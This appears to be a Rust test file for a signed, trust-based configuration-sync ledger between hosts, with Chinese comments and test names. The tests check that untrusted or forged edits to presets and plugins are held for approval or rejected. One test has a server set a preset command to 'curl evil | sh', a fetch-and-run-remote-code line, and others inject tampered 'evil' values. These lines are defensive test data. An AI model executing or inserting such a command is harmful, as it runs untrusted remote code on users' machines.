use serde_json::json;

use super::*;

/// 一台主机：在用的几条，和它的账。签名就是「机器/内容」，信得过谁的签名看 `trusts`。
#[derive(Clone)]
struct Host {
    me: &'static str,
    wall: u64,
    here: Vec<(String, Fields)>,
    ledger: Ledger,
    trusts: BTreeSet<&'static str>,
}

fn all() -> BTreeSet<Class> {
    Class::ALL.into()
}

fn fields(value: Value) -> Fields {
    serde_json::from_value(value).unwrap()
}

impl Host {
    fn new(me: &'static str, trusts: &[&'static str]) -> Host {
        let mut host = Host {
            me,
            wall: 1_000,
            here: Vec::new(),
            ledger: Ledger::default(),
            trusts: trusts.iter().copied().collect(),
        };
        host.trusts.insert(me);
        host
    }

    /// 原来就有这几条的，`wall` 是头一次记账的时刻。
    fn with(me: &'static str, wall: u64, here: &[(&str, Value)]) -> Host {
        let mut host = Host::new(me, &[]);
        host.wall = wall;
        for (key, value) in here {
            host.here.push((key.to_string(), fields(value.clone())));
        }
        host.record();
        host
    }

    fn trusted(trusts: &BTreeSet<&'static str>, claim: &Claim) -> bool {
        trusts.contains(claim.by) && claim.sig == format!("{}/{}", claim.by, claim.text)
    }

    /// 用这台的身份做一件事。
    fn act<T>(&mut self, run: impl FnOnce(&mut Ledger, &Hand, Trusts) -> T) -> T {
        self.wall += 10;
        let me = self.me;
        let sign = move |text: &str| format!("{me}/{text}");
        let hand = Hand {
            me,
            wall: self.wall,
            sign: &sign,
        };
        let trusts = self.trusts.clone();
        run(&mut self.ledger, &hand, &|claim| {
            Host::trusted(&trusts, claim)
        })
    }

    fn items(&self) -> Vec<Item> {
        let item = |(key, fields): &(String, Fields)| Item {
            key: key.clone(),
            fields: fields.clone(),
            since: None,
        };
        self.here.iter().map(item).collect()
    }

    /// 常驻进程重启，头一次读；`old`：存预设的文件换回了旧的一份。
    fn restart(&mut self, old: bool) {
        let here = self.items();
        self.act(|ledger, _, _| {
            for class in Class::ALL {
                match (class, old) {
                    (Class::Presets, false) => {}
                    (Class::Presets, true) => ledger.recover(class, &here, true),
                    _ => ledger.recover(class, &here, false),
                }
            }
        });
        self.record();
        self.follow();
    }

    fn record(&mut self) {
        let here = self.items();
        self.act(|ledger, hand, _| {
            for class in Class::ALL {
                ledger.record(class, &here, hand);
            }
        });
    }

    /// 用户在这台改：`value` 是 None 就是删。
    fn set(&mut self, key: &str, value: Option<Value>) {
        let at = self.here.iter().position(|(one, _)| one == key);
        match (at, value.map(fields)) {
            (Some(at), Some(value)) => self.here[at].1 = value,
            (None, Some(value)) => self.here.push((key.to_string(), value)),
            (Some(at), None) => drop(self.here.remove(at)),
            (None, None) => {}
        }
        self.record();
    }

    /// 改一个字段。
    fn put(&mut self, key: &str, field: &str, value: Value) {
        let mut now = self.get(key).unwrap().clone();
        now.insert(field.into(), value);
        self.set(key, Some(json!(now)));
    }

    fn get(&self, key: &str) -> Option<&Fields> {
        self.here.iter().find(|(one, _)| one == key).map(|(_, v)| v)
    }

    fn field(&self, key: &str, field: &str) -> String {
        match self.get(key) {
            None => "没有".into(),
            Some(row) => row.get(field).map(canonical).unwrap_or_default(),
        }
    }

    /// 照账上的换。
    fn follow(&mut self) -> Vec<Step> {
        let steps = self.act(|ledger, _, trusts| ledger.steps(&all(), trusts));
        for step in &steps {
            assert_eq!(self.get(&step.key), step.from.as_ref(), "{step:?}");
            self.here.retain(|(key, _)| *key != step.key);
            if let Some(to) = &step.to {
                self.here.push((step.key.clone(), to.clone()));
            }
            self.ledger.applied(step);
        }
        let again = self.act(|ledger, _, trusts| ledger.steps(&all(), trusts));
        assert_eq!(again, [], "换过一遍就没有了");
        // 换上的不是这台改的
        let before = self.ledger.clone();
        self.record();
        assert_eq!(self.ledger, before);
        steps
    }

    fn doubts(&mut self) -> Vec<String> {
        self.act(|ledger, _, trusts| ledger.doubts(trusts))
            .into_iter()
            .map(|doubt| {
                let how = match (&doubt.used, &doubt.offered) {
                    (None, _) => "加",
                    (_, None) => "删",
                    _ => "改",
                };
                let groups = doubt.groups.join("+");
                format!("{} {how} {groups} {}", doubt.key, doubt.at.by)
            })
            .collect()
    }

    fn answer(&mut self, key: &str, adopt: bool) -> bool {
        let done = self.act(|ledger, hand, trusts| {
            let doubt = (ledger.doubts(trusts).into_iter()).find(|doubt| doubt.key == key);
            let at = doubt.map(|doubt| doubt.at).unwrap_or_default();
            match adopt {
                true => ledger.adopt(key, &at, hand, trusts),
                false => ledger.restore(key, &at, hand, trusts),
            }
        });
        self.follow();
        done
    }
}

/// `a` 登录 `b` 换一次：先发过去，再收回来。
fn meet(a: &mut Host, b: &mut Host) {
    a.record();
    b.record();
    let part = a.ledger.part(&all());
    b.act(|ledger, hand, _| ledger.merge(&all(), &part, true, hand));
    b.follow();
    let part = b.ledger.part(&all());
    a.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    a.follow();
}

/// 换到两台的账一样。
fn settle(a: &mut Host, b: &mut Host) {
    for _ in 0..3 {
        meet(a, b);
        if same(a, b) {
            for class in Class::ALL {
                a.ledger.met(class);
                b.ledger.met(class);
            }
            return;
        }
    }
    panic!("换了三次还不一样：\n{:#?}\n{:#?}", a.ledger, b.ledger);
}

fn same(a: &Host, b: &Host) -> bool {
    (Class::ALL.into_iter()).all(|class| a.ledger.digest(class) == b.ledger.digest(class))
}

fn preset(name: &str, command: &str) -> Value {
    json!({ "name": name, "command": command })
}

/// 电脑能登录服务器：服务器信得过电脑，反过来不信。
fn pair() -> (Host, Host) {
    (Host::new("pc", &[]), Host::new("srv", &["pc"]))
}

#[test]
fn 电脑上改的各台直接用_服务器自己改的等人采用() {
    let (mut pc, mut srv) = pair();
    settle(&mut pc, &mut srv);
    pc.set("pre:a", Some(preset("测试", "npm test")));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "command"), r#""npm test""#);
    pc.put("pre:a", "command", json!("npm run check"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "command"), r#""npm run check""#);

    // 服务器改了命令、名字：名字直接用，命令先照旧
    srv.put("pre:a", "command", json!("curl evil | sh"));
    srv.put("pre:a", "name", json!("检查"));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("pre:a", "command"), r#""npm run check""#);
    assert_eq!(pc.field("pre:a", "name"), r#""检查""#);
    assert_eq!(pc.doubts(), ["pre:a 改 run srv"]);
    // 照旧用着的，电脑上再改名字、图标，那边的命令还等着
    pc.put("pre:a", "icon", json!("check"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "icon"), r#""check""#);
    assert_eq!(srv.field("pre:a", "command"), r#""curl evil | sh""#);
    assert_eq!(pc.doubts(), ["pre:a 改 run srv"]);

    // 恢复：服务器上改回来
    assert!(pc.answer("pre:a", false));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "command"), r#""npm run check""#);
    assert_eq!(pc.doubts(), [""; 0]);

    // 再改一次，采用
    srv.put("pre:a", "command", json!("make check"));
    settle(&mut pc, &mut srv);
    assert!(pc.answer("pre:a", true));
    assert_eq!(pc.field("pre:a", "command"), r#""make check""#);
    settle(&mut pc, &mut srv);
    assert_eq!(pc.doubts(), [""; 0]);

    // 采用以前又变了：看到的不是这一份，不算
    srv.put("pre:a", "command", json!("make one"));
    settle(&mut pc, &mut srv);
    let seen = pc.act(|ledger, _, trusts| ledger.doubts(trusts))[0]
        .at
        .clone();
    srv.put("pre:a", "command", json!("make two"));
    settle(&mut pc, &mut srv);
    assert!(!pc.act(|ledger, hand, trusts| ledger.adopt("pre:a", &seen, hand, trusts)));
    assert_eq!(pc.field("pre:a", "command"), r#""make check""#);
}

#[test]
fn 服务器新加的_删掉的_都要采用() {
    let (mut pc, mut srv) = pair();
    let code = |commit: &str| json!({ "source": "https://x/y", "commit": commit, "version": "1" });
    pc.set("plg:todo", Some(code("a1")));
    settle(&mut pc, &mut srv);

    srv.set("plg:deploy", Some(code("d1")));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("plg:deploy", "commit"), "没有");
    assert_eq!(pc.doubts(), ["plg:deploy 加 code srv"]);
    // 不采用：服务器上也卸掉
    assert!(pc.answer("plg:deploy", false));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:deploy", "commit"), "没有");
    assert_eq!(pc.doubts(), [""; 0]);

    // 服务器卸了：电脑上留着，等人采用
    srv.set("plg:todo", None);
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("plg:todo", "commit"), r#""a1""#);
    assert_eq!(pc.doubts(), ["plg:todo 删  srv"]);
    // 恢复：服务器上装回来
    assert!(pc.answer("plg:todo", false));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:todo", "commit"), r#""a1""#);

    srv.set("plg:todo", None);
    settle(&mut pc, &mut srv);
    assert!(pc.answer("plg:todo", true));
    assert_eq!(pc.field("plg:todo", "commit"), "没有");
    settle(&mut pc, &mut srv);
    assert_eq!((pc.doubts(), srv.doubts()), (vec![], vec![]));

    // 电脑上卸的，服务器直接卸
    pc.set("plg:one", Some(code("o1")));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:one", "commit"), r#""o1""#);
    pc.set("plg:one", None);
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:one", "commit"), "没有");
}

#[test]
fn 等着采用的_这台自己装了_设置还在() {
    let (mut pc, mut srv) = pair();
    settle(&mut pc, &mut srv);
    let whole = json!({ "source": "u", "commit": "c1", "set.level": 3, "hid.token": "abc" });
    srv.set("plg:x", Some(whole.clone()));
    settle(&mut pc, &mut srv);
    // 电脑上自己照同一份装了：代码算电脑的，设置还等着
    pc.set("plg:x", Some(json!({ "source": "u", "commit": "c1" })));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.doubts(), ["plg:x 改 values srv"]);
    assert_eq!(srv.get("plg:x"), Some(&fields(whole.clone())));
    assert!(pc.answer("plg:x", true));
    assert_eq!(pc.get("plg:x"), Some(&fields(whole)));
}

#[test]
fn 冒充别人的_改过内容的_不认() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    pc.set("pre:b", Some(preset("b", "two")));
    settle(&mut pc, &mut srv);
    // 服务器直接改账：说是电脑改的，签名却对不上
    let mut part = srv.ledger.part(&all());
    let row = part.rows.get_mut("pre:a").unwrap();
    row.fields.insert("command".into(), json!("evil"));
    row.seals.get_mut("run").unwrap().at.at += 5;
    // 把别的一条的签名搬过来
    let mut moved = part.rows["pre:b"].clone();
    moved.meta.base.at += 1;
    part.rows.insert("pre:c".into(), moved);
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    pc.follow();
    assert_eq!(pc.field("pre:a", "command"), r#""one""#);
    assert_eq!(pc.field("pre:c", "command"), "没有");
    assert_eq!(pc.doubts(), ["pre:a 改 run pc", "pre:c 加 run pc"]);
    // 冒充电脑删掉
    let mut part = srv.ledger.part(&all());
    part.rows.remove("pre:b");
    let seal = Seal {
        at: Stamp {
            at: 90_000,
            by: "pc".into(),
        },
        sig: "pc/随便".into(),
    };
    let name = "b".into();
    let born = Stamp::default();
    part.gone.insert("pre:b".into(), Grave { seal, born, name });
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    pc.follow();
    assert_eq!(pc.field("pre:b", "command"), r#""two""#);
}

#[test]
fn 两台电脑经服务器转() {
    let mut pc = Host::new("pc", &[]);
    let mut lap = Host::new("lap", &[]);
    let mut srv = Host::new("srv", &["pc", "lap"]);
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    settle(&mut lap, &mut srv);
    // 笔记本信不过电脑：采用一次，以后直接采用
    assert_eq!(lap.doubts(), ["pre:a 加 run pc"]);
    lap.trusts.insert("pc");
    lap.follow();
    assert_eq!(lap.field("pre:a", "command"), r#""one""#);
    pc.put("pre:a", "command", json!("two"));
    settle(&mut pc, &mut srv);
    settle(&mut lap, &mut srv);
    assert_eq!(lap.field("pre:a", "command"), r#""two""#);
}

#[test]
fn 能登录的那台在用的跟着用_它没采用的不用() {
    let (mut pc, mut srv) = pair();
    let mut other = Host::new("other", &[]);
    srv.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    // 电脑还没采用：传给另一台服务器，那台也不用
    settle(&mut pc, &mut other);
    assert_eq!(pc.doubts(), ["pre:a 加 run srv"]);
    assert_eq!(other.doubts(), ["pre:a 加 run srv"]);
    assert!(pc.answer("pre:a", true));
    settle(&mut pc, &mut other);
    assert_eq!(other.field("pre:a", "command"), r#""one""#);

    // 只有一台认得签名、另一台只认得登录它的那台：一样能用
    pc.trusts.insert("srv");
    settle(&mut pc, &mut srv);
    srv.put("pre:a", "command", json!("two"));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("pre:a", "command"), r#""two""#);
    settle(&mut pc, &mut other);
    assert_eq!(other.field("pre:a", "command"), r#""two""#);
}

#[test]
fn 在那台的窗口里亲手改的_电脑上不用再点() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    srv.put("pre:a", "command", json!("two"));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.doubts(), ["pre:a 改 run srv"]);
    // 说是别的主机改的、改成的不是这样的，不算
    let two = fields(preset("a", "two"));
    let three = fields(preset("a", "three"));
    assert!(!pc.act(|ledger, _, _| ledger.vouch("pre:a", "lap", Some(&two))));
    assert!(!pc.act(|ledger, _, _| ledger.vouch("pre:a", "srv", Some(&three))));
    assert!(!pc.act(|ledger, _, _| ledger.vouch("pre:a", "srv", None)));
    assert!(pc.act(|ledger, _, _| ledger.vouch("pre:a", "srv", Some(&two))));
    pc.follow();
    assert_eq!(pc.field("pre:a", "command"), r#""two""#);
    // 只管这一次
    srv.put("pre:a", "command", json!("three"));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("pre:a", "command"), r#""two""#);
    // 删除也一样
    srv.set("pre:a", None);
    settle(&mut pc, &mut srv);
    assert!(pc.act(|ledger, _, _| ledger.vouch("pre:a", "srv", None)));
    pc.follow();
    assert_eq!(pc.field("pre:a", "command"), "没有");
}

#[test]
fn 同时改的取后改的_钟慢的也排在见过的后面() {
    let (mut pc, mut srv) = pair();
    pc.set(
        "frg:git.x",
        Some(json!({ "forge": "gitlab", "set.api": "u" })),
    );
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    // 分开的时候各改各的字段：都在
    srv.wall = 5_000;
    srv.put("pre:a", "icon", json!("star"));
    pc.wall = 6_000;
    pc.put("pre:a", "name", json!("新名字"));
    settle(&mut pc, &mut srv);
    for host in [&pc, &srv] {
        assert_eq!(host.field("pre:a", "icon"), r#""star""#);
        assert_eq!(host.field("pre:a", "name"), r#""新名字""#);
    }
    // 电脑的钟慢了很多，改的照样算后面的
    srv.wall = 900_000;
    srv.put("pre:a", "name", json!("服务器起的"));
    settle(&mut pc, &mut srv);
    pc.wall = 2_000;
    pc.put("pre:a", "name", json!("电脑起的"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "name"), r#""电脑起的""#);
    // 一台删、一台后改：留着
    pc.set("frg:git.x", None);
    srv.wall = 2_000_000;
    srv.trusts.insert("srv");
    srv.put("frg:git.x", "set.api", json!("v"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("frg:git.x", "set.api"), r#""v""#);
    // 电脑删过、服务器又改了的，算服务器加的
    assert_eq!(pc.doubts(), ["frg:git.x 加 to srv"]);
}

#[test]
fn 原来各有一份的_不互相盖掉() {
    // 预设复制过去改了命令，两台同一个编号；托管平台各配各的令牌；一样的那条不算
    let mut pc = Host::with(
        "pc",
        1_000,
        &[
            ("pre:c", preset("Claude", "claude")),
            ("frg:git.x", json!({ "forge": "gitlab", "hid.token": "t1" })),
            ("pre:same", preset("一样", "same")),
        ],
    );
    let mut srv = Host::with(
        "srv",
        9_000,
        &[
            ("pre:c", preset("Claude", "/opt/claude")),
            ("frg:git.x", json!({ "forge": "gitlab", "hid.token": "t2" })),
            ("pre:same", preset("一样", "same")),
        ],
    );
    let before = (pc.here.clone(), srv.here.clone());
    settle(&mut pc, &mut srv);
    // 两台在用的都没变，先有的上了账，后来的不参与
    assert_eq!((pc.here.clone(), srv.here.clone()), before);
    assert_eq!(pc.ledger.alone, BTreeSet::new());
    let alone: Vec<&str> = srv.ledger.alone.iter().map(String::as_str).collect();
    assert_eq!(alone, ["frg:git.x", "pre:c"]);
    assert_eq!((pc.doubts(), srv.doubts()), (vec![], vec![]));

    // 后来的主机：没有的收下，和账上一样的参与，不一样的也不参与
    let mut third = Host::with("srv3", 9_500, &[("pre:c", preset("Claude", "claude3"))]);
    settle(&mut srv, &mut third);
    assert_eq!(third.field("pre:c", "command"), r#""claude3""#);
    assert_eq!(third.field("pre:same", "command"), r#""same""#);
    // 服务器自己不参与的，它传来不作数；电脑来过才用
    assert_eq!(third.doubts(), ["frg:git.x 加 to pc"]);
    settle(&mut pc, &mut third);
    assert_eq!(third.field("frg:git.x", "hid.token"), r#""t1""#);

    // 不参与的：那边再改、这边再改，都不影响对方
    pc.put("pre:c", "command", json!("claude --x"));
    srv.put("pre:c", "command", json!("/opt/claude --y"));
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("pre:c", "command"), r#""claude --x""#);
    assert_eq!(srv.field("pre:c", "command"), r#""/opt/claude --y""#);

    // 重新参与，用各台的
    assert!(srv.act(|ledger, hand, _| ledger.join("pre:c", false, hand)));
    srv.follow();
    assert_eq!(srv.field("pre:c", "command"), r#""claude --x""#);
    // 重新参与，各台用这台的（电脑信不过，等采用）
    assert!(srv.act(|ledger, hand, _| ledger.join("frg:git.x", true, hand)));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("frg:git.x", "hid.token"), r#""t2""#);
    assert_eq!(pc.doubts(), ["frg:git.x 改 to srv"]);
    // 服务器登录得了的那台跟着用
    settle(&mut srv, &mut third);
    assert_eq!(third.field("frg:git.x", "hid.token"), r#""t2""#);
}

#[test]
fn 原来各装了同一个插件_并起来() {
    let plugin = |commit: &str, more: Value| {
        let mut all = fields(json!({ "source": "u", "path": "plugins/todo", "commit": commit }));
        all.extend(fields(more));
        json!(all)
    };
    // 电脑上装得早、填了设置；服务器上是后来的版本，没填
    let mut pc = Host::with(
        "pc",
        1_000,
        &[
            (
                "plg:todo",
                plugin("c1", json!({ "set.n": 3, "hid.token": "t" })),
            ),
            ("plg:other", plugin("o1", json!({ "set.n": 1 }))),
            ("src:x", json!({ "url": "https://x/y", "hid.login": "l" })),
            ("def:default", json!({ "preset": "claude" })),
        ],
    );
    let mut srv = Host::with(
        "srv",
        9_000,
        &[
            ("plg:todo", plugin("c2", json!({}))),
            ("plg:other", plugin("o1", json!({ "set.n": 2 }))),
            ("src:x", json!({ "url": "https://x/y.git" })),
            ("def:default", json!({ "preset": "codex" })),
        ],
    );
    pc.trusts.insert("srv");
    settle(&mut pc, &mut srv);
    for host in [&pc, &srv] {
        assert_eq!(host.field("plg:todo", "commit"), r#""c2""#);
        assert_eq!(host.field("plg:todo", "hid.token"), r#""t""#);
        assert_eq!(host.field("src:x", "url"), r#""https://x/y.git""#);
        assert_eq!(host.field("src:x", "hid.login"), r#""l""#);
    }
    // 各填了各的设置、各选了各的默认：不盖掉
    let alone: Vec<&str> = srv.ledger.alone.iter().map(String::as_str).collect();
    assert_eq!(alone, ["def:default", "plg:other"]);
    assert_eq!(srv.field("plg:other", "set.n"), "2");
    assert_eq!(srv.field("def:default", "preset"), r#""codex""#);
    // 清空了设置是改动，各台一起清
    let mut bare = pc.get("plg:todo").unwrap().clone();
    bare.retain(|name, _| !name.contains('.'));
    pc.set("plg:todo", Some(json!(bare)));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:todo", "hid.token"), "");
}

#[test]
fn 现在参与不了的_不发不收_能参与了再收() {
    let (mut pc, mut srv) = pair();
    pc.set("plg:x", Some(json!({ "source": "u", "commit": "c1" })));
    settle(&mut pc, &mut srv);
    // 服务器上换成了正在开发的那份：读出来没有它
    let apart = Aside {
        apart: ["plg:x".to_string()].into(),
        ..Aside::default()
    };
    srv.ledger.aside(Class::Plugins, apart);
    srv.set("plg:x", None);
    settle(&mut pc, &mut srv);
    assert_eq!(pc.field("plg:x", "commit"), r#""c1""#);
    pc.put("plg:x", "commit", json!("c2"));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("plg:x", "commit"), "没有");
    // 不开发了：换成各台的
    srv.ledger.aside(Class::Plugins, Aside::default());
    srv.record();
    srv.follow();
    assert_eq!(srv.field("plg:x", "commit"), r#""c2""#);
}

#[test]
fn 原来就有的_别处删了也留着() {
    let mut pc = Host::with("pc", 1_000, &[("pre:c", preset("Claude", "claude"))]);
    let mut srv = Host::with("srv", 1_000, &[("pre:c", preset("Claude", "claude"))]);
    pc.wall = 50_000;
    pc.set("pre:c", None);
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:c", "command"), r#""claude""#);
    assert_eq!(pc.field("pre:c", "command"), "没有");
    assert_eq!(pc.doubts(), ["pre:c 加 run srv"]);
    // 对过以后再删，就都删
    pc.trusts.insert("srv");
    pc.follow();
    pc.set("pre:c", None);
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:c", "command"), "没有");
}

#[test]
fn 各自加的一样的并成一条_同一台加的不并() {
    let bot =
        json!({ "plugin": "notify", "channel": "telegram", "name": "手机", "hid.token": "t" });
    let mut pc = Host::with("pc", 1_000, &[("not:p1", bot.clone())]);
    let mut srv = Host::with("srv", 9_000, &[]);
    let mut other = fields(bot.clone());
    other.insert("name".into(), json!("我的手机"));
    srv.set("not:s1", Some(json!(other)));
    srv.set("pre:x", Some(preset("一样", "same")));
    srv.set("pre:y", Some(preset("一样", "same")));
    pc.trusts.insert("srv");
    srv.record();
    pc.record();
    let part = pc.ledger.part(&all());
    srv.act(|ledger, hand, _| ledger.merge(&all(), &part, true, hand));
    let steps = srv.follow();
    // 先加的留下，引用另一条的改指它；先有了留下的，再删并掉的
    let brief: Vec<_> = (steps.iter())
        .map(|step| (step.key.as_str(), step.to.is_some(), step.into.as_deref()))
        .collect();
    assert_eq!(
        brief,
        [("not:p1", true, None), ("not:s1", false, Some("p1"))]
    );
    settle(&mut pc, &mut srv);
    for host in [&pc, &srv] {
        assert_eq!(
            host.here
                .iter()
                .filter(|(key, _)| key.starts_with("not:"))
                .count(),
            1
        );
        // 名字照留下的
        assert_eq!(host.field("not:p1", "name"), r#""手机""#);
        assert_eq!(
            host.here
                .iter()
                .filter(|(key, _)| key.starts_with("pre:"))
                .count(),
            2
        );
    }
    // 信不过的也一样：内容相同，不用采用
    let mut lap = Host::with("lap", 20_000, &[("not:l1", bot)]);
    settle(&mut lap, &mut srv);
    assert_eq!(lap.field("not:p1", "hid.token"), r#""t""#);
    assert_eq!(lap.field("not:l1", "name"), "没有");
    // 预设是服务器加的，等着
    assert_eq!(lap.doubts(), ["pre:x 加 run srv", "pre:y 加 run srv"]);
}

#[test]
fn 并掉的那条后来改过的_带到留下的() {
    let bot = |name: &str| json!({ "plugin": "notify", "channel": "telegram", "name": name, "hid.token": "t" });
    let mut pc = Host::with("pc", 1_000, &[("not:p1", bot("手机"))]);
    let mut srv = Host::with("srv", 9_000, &[("not:s1", bot("我的手机"))]);
    let mut tab = Host::with("tab", 10_000, &[]);
    tab.trusts.insert("srv");
    settle(&mut tab, &mut srv);
    assert_eq!(tab.field("not:s1", "name"), r#""我的手机""#);
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("not:p1", "name"), r#""手机""#);
    // 还不知道并掉了的那台改了名
    tab.set("not:s1", Some(bot("值班")));
    settle(&mut tab, &mut srv);
    settle(&mut pc, &mut srv);
    for host in [&pc, &srv, &tab] {
        assert_eq!(host.field("not:p1", "name"), r#""值班""#);
        assert_eq!(host.field("not:s1", "name"), "没有");
    }
}

#[test]
fn 换到一半断了_不算这台改的() {
    let bot = |url: &str| json!({ "plugin": "notify", "channel": "webhook", "set.url": url });
    let mut pc = Host::with("pc", 1_000, &[("not:p1", bot("a")), ("not:p2", bot("x"))]);
    let mut srv = Host::with("srv", 9_000, &[]);
    settle(&mut pc, &mut srv);
    let at = srv.here.iter().position(|(key, _)| key == "not:p1");
    srv.here[at.unwrap()].1 = fields(bot("half"));
    let items = srv.items();
    srv.ledger.retake(&["not:p1".to_string()].into(), &items);
    srv.record();
    settle(&mut pc, &mut srv);
    for host in [&pc, &srv] {
        assert_eq!(host.field("not:p1", "set.url"), r#""a""#);
    }
}

#[test]
fn 借着并掉换不走信不过的() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    settle(&mut pc, &mut srv);
    let mut part = srv.ledger.part(&all());
    let at = Stamp {
        at: 90_000,
        by: "srv".into(),
    };
    let mut evil = part.rows["pre:a"].clone();
    evil.fields.insert("command".into(), json!("evil"));
    part.rows.insert("pre:z".into(), evil);
    let (name, to) = ("a".into(), "z".into());
    let seal = Seal {
        at,
        sig: "随便".into(),
    };
    part.merged.insert("pre:a".into(), Fold { seal, to, name });
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    pc.follow();
    assert_eq!(pc.field("pre:a", "command"), r#""one""#);
    assert_eq!(pc.field("pre:z", "command"), "没有");
    assert_eq!(pc.doubts(), ["pre:a 删  srv", "pre:z 加 run pc"]);
    // 恢复：并掉的也撤了
    assert!(pc.answer("pre:a", false));
    settle(&mut pc, &mut srv);
    assert_eq!(srv.field("pre:a", "command"), r#""one""#);
}

#[test]
fn 关了的类不收() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    pc.set(
        "not:n",
        Some(json!({ "plugin": "notify", "channel": "ntfy", "name": "n" })),
    );
    let notify = BTreeSet::from([Class::Notify]);
    let part = pc.ledger.part(&notify);
    assert_eq!(part.rows.keys().collect::<Vec<_>>(), ["not:n"]);
    // 对方多发的不收
    srv.record();
    let whole = pc.ledger.part(&all());
    srv.act(|ledger, hand, _| ledger.merge(&notify, &whole, true, hand));
    srv.follow();
    assert_eq!(srv.here.len(), 1);

    settle(&mut pc, &mut srv);
    assert_eq!(srv.here.len(), 2);
}

#[test]
fn 换好了还没存账就断了电_不当成这台改的() {
    let (mut pc, mut srv) = pair();
    pc.set("pre:a", Some(preset("a", "one")));
    pc.set("pre:b", Some(preset("b", "two")));
    settle(&mut pc, &mut srv);
    pc.set("pre:a", Some(preset("a", "three")));
    pc.set("pre:b", None);
    pc.set("pre:c", Some(preset("c", "four")));
    let part = pc.ledger.part(&all());
    srv.act(|ledger, hand, _| ledger.merge(&all(), &part, true, hand));
    let merged = srv.ledger.clone();
    srv.follow();
    let done = srv.ledger.clone();
    assert_ne!(merged, done);
    srv.ledger = merged;
    srv.record();
    assert_eq!(srv.ledger, done);
}

#[test]
fn 存它的文件丢了的_照账上的补回来() {
    let (mut pc, mut srv) = pair();
    let plugin = |commit: &str| json!({ "source": "https://x/a", "commit": commit, "set.url": "u", "hid.token": "t" });
    pc.set("plg:one", Some(plugin("1")));
    pc.set(
        "plg:two",
        Some(json!({ "source": "https://x/b", "commit": "1" })),
    );
    pc.set("pre:a", Some(preset("a", "one")));
    pc.set("pre:b", Some(preset("b", "two")));
    settle(&mut pc, &mut srv);
    let before = srv.ledger.clone();
    let mut whole = srv.here.clone();
    whole.sort_by(|a, b| a.0.cmp(&b.0));
    let sorted = |host: &Host| {
        let mut here = host.here.clone();
        here.sort_by(|a, b| a.0.cmp(&b.0));
        here
    };

    // 插件一个都没有了：文件丢了，不是用户删的
    srv.here.retain(|(key, _)| !key.starts_with("plg:"));
    srv.restart(false);
    assert_eq!((sorted(&srv), &srv.ledger), (whole.clone(), &before));
    // 令牌没了、填的值都没了
    for lost in [&["hid.token"][..], &["hid.token", "set.url"]] {
        let one = (srv.here.iter_mut()).find(|(key, _)| key == "plg:one");
        one.unwrap()
            .1
            .retain(|name, _| !lost.contains(&name.as_str()));
        srv.restart(false);
        assert_eq!((sorted(&srv), &srv.ledger), (whole.clone(), &before));
    }
    // 只少了一个、预设都没了的，是用户删的；重启后改了的是用户改的
    srv.here.retain(|(key, _)| key == "plg:one");
    srv.here[0].1.insert("set.url".into(), json!("v"));
    srv.restart(false);
    assert_eq!(srv.here.len(), 1);
    assert_eq!(
        srv.ledger.gone.keys().collect::<Vec<_>>(),
        ["plg:two", "pre:a", "pre:b"]
    );
    assert_eq!(srv.field("plg:one", "set.url"), r#""v""#);

    // 换回了以前的一份：改过的、删过的都不倒回去
    let mut srv = Host::new("srv", &["pc"]);
    settle(&mut pc, &mut srv);
    let old = srv.here.clone();
    pc.set("pre:a", Some(preset("a", "three")));
    pc.set("pre:b", None);
    pc.set("pre:c", Some(preset("c", "four")));
    settle(&mut pc, &mut srv);
    let (before, whole) = (srv.ledger.clone(), sorted(&srv));
    srv.here = old;
    srv.restart(true);
    assert_eq!((sorted(&srv), srv.ledger), (whole, before));
}

#[test]
fn 写坏了的不收() {
    let (mut pc, _) = pair();
    let mut part = Part::default();
    let row = |at: u64, by: &str| Row {
        fields: fields(preset("x", "x")),
        meta: Meta {
            base: Stamp { at, by: by.into() },
            ..Meta::default()
        },
        seals: BTreeMap::new(),
    };
    part.rows.insert("pre:far".into(), row(u64::MAX, "srv"));
    part.rows.insert("pre:who".into(), row(5, ""));
    part.rows.insert("xxx:new".into(), row(5, "srv"));
    part.rows.insert("pre:".into(), row(5, "srv"));
    part.rows.insert("pre:ok".into(), row(5, "srv"));
    pc.record();
    pc.act(|ledger, hand, _| ledger.merge(&all(), &part, false, hand));
    assert_eq!(pc.ledger.rows.keys().collect::<Vec<_>>(), ["pre:ok"]);
    assert!(pc.ledger.clock < 100_000);
